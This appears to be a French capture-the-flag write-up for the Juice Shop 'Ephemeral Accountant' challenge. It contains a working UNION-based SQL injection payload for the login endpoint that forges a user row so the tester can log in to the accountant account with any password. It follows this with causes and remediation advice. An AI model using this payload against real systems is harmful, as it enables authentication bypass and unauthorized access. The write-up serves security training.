# Ephemeral Accountant

- **Catégorie** : Injection - SQL Injection
- **Difficulté** : 5
- **Tags** : SQL Injection, UNION-based, Account Creation, Authentication Bypass

## Méthodologie

1. Compréhension de la structure de la table Users
   - Table : `Users`
   - Schéma SQL (extrait):
   ```sql
   CREATE TABLE `Users` (
     `id` INTEGER PRIMARY KEY AUTOINCREMENT,
     `username` VARCHAR(255) DEFAULT '',
     `email` VARCHAR(255) UNIQUE,
     `password` VARCHAR(255),
     `role` VARCHAR(255) DEFAULT 'customer',
     ...
     `deletedAt` DATETIME
   );
   ```

2. Identification de la cible
   - Compte cible : `acc0unt4nt@juice-sh.op`
   - Rôle : `accounting`
   - Objectif : Se connecter à ce compte sans connaître le mot de passe

3. Interception de la requête de login
   - Technique : Man-in-the-middle
   - Outils : Burp Suite
   - Endpoint : Login API

4. Création d'un compte temporaire via UNION injection
   - Technique : UNION-based SQL Injection
   - Payload complet (remplir manuellement tous les champs de la table):
   ```json
   {
     "email": "' UNION SELECT * FROM (SELECT 1000 as 'id', '' as 'username', 'acc0unt4nt@juice-sh.op' as 'email', 'zacceaeaze' as 'password', 'accounting' as 'role', '' as 'deluxeToken', '127.0.0.1' as 'lastLoginIp', 'default.svg' as 'profileImage', '' as 'totpSecret', 1 as 'isActive', '2020-08-30 11:12:13.456 +00:00' as 'createdAt', '2020-08-30 11:12:13.456 +00:00' as 'updatedAt', null as 'deletedAt')--",
     "password": "azeaze"
   }
   ```
   - Résultat : Connexion au compte accountant avec un mot de passe arbitraire

## Vulnérabilité

- **Type** : SQL Injection (UNION-based) + Authentication Bypass
- **Composant affecté** : API - Endpoint de login
- **Sévérité** : Critique
- **Cause** : 
  - Absence de requêtes préparées
  - Concaténation directe des inputs dans les requêtes SQL
  - Possibilité d'injecter des résultats arbitraires via UNION

## Risques

- Bypass complet de l'authentification
- Accès à n'importe quel compte (y compris privilégiés)
- Injection de données temporaires dans les résultats de requête
- Compromission totale du système d'authentification
- Impact métier : Violation de comptes, accès non autorisé aux données sensibles, responsabilité légale

## Actions

- **Correction** : 
  - **CRITIQUE** : Utiliser des Prepared Statements exclusivement
  - Implémenter un ORM sécurisé
  - Ne JAMAIS concaténer l'input dans les requêtes SQL
  - Validation stricte de tous les inputs
  - Hashing sécurisé des mots de passe (bcrypt/Argon2)
  
- **Prévention** : 
  - Audits de sécurité réguliers
  - Tests d'injection SQL automatisés
  - WAF avec règles anti-SQL injection
  - Principe du moindre privilège pour les comptes DB
  - Monitoring des patterns d'authentification anormaux
  - Formation obligatoire des développeurs
  - Code reviews systématiques avec checklist sécurité

## Conclusion

- Compétences acquises : Exploitation avancée de SQL Injection UNION-based pour contourner l'authentification en injectant des résultats arbitraires, démontrant la criticité absolue des requêtes préparées.